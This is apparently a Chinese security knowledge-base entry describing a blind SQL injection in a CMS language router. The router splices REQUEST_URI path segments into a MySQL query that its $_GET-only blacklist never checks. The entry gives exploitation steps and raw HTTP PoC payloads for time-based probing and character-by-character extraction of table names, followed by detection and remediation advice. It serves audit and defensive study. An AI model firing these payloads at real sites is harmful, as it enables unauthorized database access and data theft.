---
id: web-generic-sqli-cms-request-uri-path-language-blind
title: CMS 语言路由 REQUEST_URI 路径段 SQL 注入：web_language_ml 把 URL 前两段直拼 language_url 查询
type: scenario
domain: web
path: web/generic/sqli
technique: request-uri-path-segment-sqli
aliases:
- REQUEST_URI 路径注入
- URL 路径段 SQL 注入
- web_language_ml 注入
- language_url 注入
- 路径段闭合单引号盲注
tags:
- php
- sqli
- mysql
- request-uri
- path-injection
- time-based-blind
- blind-sqli
- code-audit
- semcms
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V829
  verified_at: '2026-11-15T21:03:11+08:00'
  notes: 已对照原文《某新版本商贸系统的代码审计》全文与5张截图核对：REQUEST_URI 经 explode 后 [1]/[2] 直拼 sc_language.language_url 查询与原文代码一致；verify_str 黑名单只遍历 $_GET，路径段不经过滤，单引号可闭合的判定成立；原文给出 /index.php/'or(sleep(3))or' 与 or+if(...)# 的 PoC 形态，但无成功延时截图，属未经实测的审计结论，confidence medium 合理。dedup 最高候选（xhinkuOA base64 fname、SEMCMS languageID 反斜杠拆词、图片路径文件名宽字节等）均非同链，keep。原文未声明受影响版本故未设版本。未验证点：未复现环境实测路径段注入延时。
---

## 一句话结论

CMS 在语言路由里把 `$_SERVER['REQUEST_URI']` 按 `/` 切分后的路径段直接拼进 `sc_language` 查询的单引号字符串，且这份原始路径不经过只遍历 `$_GET` 的黑名单过滤；在 `/index.php/<payload>` 的第二个路径段用单引号闭合，即可做布尔或时间盲注。

## 原理

- **入口与数据流**：公共文件 `web_inc.php` 被所有前台页面包含，其中执行：
  `$web_urls=$_SERVER["REQUEST_URI"];`
  `$web_urls=explode("/", $web_urls);`
  `$urlml=web_language_ml(@$web_urls[1],@$web_urls[2],$db_conn);`
  访问 `/index.php/xxx` 时 `$web_urls[1]` 为 `index.php`、`$web_urls[2]` 为 `xxx`，两段都来自请求路径。
- **Sink**：`web_language_ml($web_urls1,$web_urls2,$db_conn)` 中直接拼接：
  `select * from sc_language where language_url='$web_urls1' or language_url='$web_urls2' and language_open=1`
  两个参数都位于单引号字符串内，没有转义函数、没有预处理。
- **为什么过滤失效**：应用的 `verify_str()` 黑名单只遍历 `$_GET` 的键值，`REQUEST_URI` 路径段完全不经过它；路径中的单引号也不会被 URL 编码，可以直接闭合字符串。于是 GET 层的 select/union/引号/空格黑名单对路径注入毫无作用。
- **表达式成立的原因**：注入后语句形如
  `... language_url='index.php' or language_url=''or(sleep(3))or'' and language_open=1`。
  MySQL 中 `AND` 优先级高于 `OR`，`language_open=1` 只约束第二个 `or` 分支，不影响 `or(sleep(3))` 作为布尔表达式执行；函数调用不需要空格，`or(sleep(3))or` 即可完成时间盲注。
- **路径中的空格问题**：SEO/语言路由对路径里的空格、`%0a`、`/**/` 处理不稳定（会被当成字符串或路径分隔），原文改用 `+` 作为分隔（如 `or+if(...)`，MySQL 把 `+` 解析为一元加号，等价于无空格写法）；`#` 注释符需用原始 HTTP 请求发送，浏览器会把 `#` 当片段截断。

## 触发条件

- 应用使用上述语言路由逻辑，把 `REQUEST_URI` 分段直接拼入 SQL。
- Web 服务器把带单引号的原始路径原样交给 PHP（Apache/Nginx 常规配置均如此），路径未被规范化或重写丢弃。
- 目标为 MySQL/Mysqli，且路径长度与字符（引号、括号、`+`、`#`）未被服务器层拦截。
- 数据库报错关闭时仍可用布尔/时间盲注；有回显时可尝试 UNION（需列数匹配）。

## 利用步骤

1. 先发基线请求 `/index.php/1`（第二段非注入），确认页面正常。
2. 发送 `/index.php/'or(sleep(3))or'`，比较响应耗时；若延迟约 3 秒，确认路径段单引号闭合与函数执行成立。
3. 无空格布尔盲注：用 `or+if(<条件>,sleep(n),0)` 形态，把 `substr((select ...),1,1)>'a'` 等条件放入 `if`，按响应延迟判断真假。
4. 逐字符提取 `information_schema.tables` 与目标表字段；需要字符串常量时注意外层字符串已被闭合，内部引号可正常使用，末尾用 `#` 注释掉残余的 `' and language_open=1`。
5. 若 `#` 或 `+` 被拦截，改用 `%23`、`-- ` 等注释形态或调整分隔符，重新验证。

## PoC

最小时间盲注（原始 HTTP 请求，路径中的 `#` 需送达服务端）：

```http
GET /index.php/'or(sleep(3))or' HTTP/1.1
Host: target
```

布尔/时间条件提取示例（原文给出的完整语句形态，发送时按目标环境调整分隔与编码）：

```http
GET /index.php/1'or+if(substr((select+min(table_name)from(information_schema.tables)where+table_schema=(database())&&table_name!='sc_banner'),1,1)>'a',sleep(15),1)# HTTP/1.1
Host: target
```

注：上述为代码审计得出的 PoC 形态，未经成功延时/回显记录验证，需在目标环境按路径规则微调。

## 变体与关联

- 变体：同一入口若 `$web_urls[1]` 也可控（路径第一段非固定 `index.php`），同样可注入。
- 变体：其它把 `REQUEST_URI`/`PATH_INFO` 分段拼 SQL 的路由（语言切换、伪静态、面包屑）均可套用“路径段不经过 GET 过滤 + 单引号闭合”的思路。
- 关联：[[web-generic-sqli-keyword-blacklist-stripslashes-split-backslash-bypass]]（同一 CMS 的 `languageID` POST 注入，同一 `web_inc.php` 公共入口，但 sink 与绕过点不同：那条是黑名单后 `stripslashes` 拆词绕过，本条是路径不经过 GET 过滤）；[[web-generic-sqli-path-userid-arithmetic-expression]]（同为路径参数注入，但那条是数字型算术表达式）。

## 检测与防御

- 修复：语言路由参数改用参数化查询/预处理；路径段只允许白名单字符（字母数字、`-`、`_`），不参与 SQL 拼接。
- 过滤顺序与范围：不要只过滤 `$_GET`/`$_POST`，所有进入 SQL 的输入（含 `REQUEST_URI`、`PATH_INFO`、Cookie）统一参数化。
- 检测特征：请求路径段出现单引号、`or(`、`sleep(`、`if(`、`substr(`、`information_schema`、`#` 及大量 `+` 分隔的关键词；同一 URL 路径后缀被反复更换并伴随响应时间波动。
- 日志/防护：WAF 覆盖 URL 路径而不只是查询串；对路径中引号与 SQL 函数名做拦截；数据库账号最小权限，关闭冗余报错。
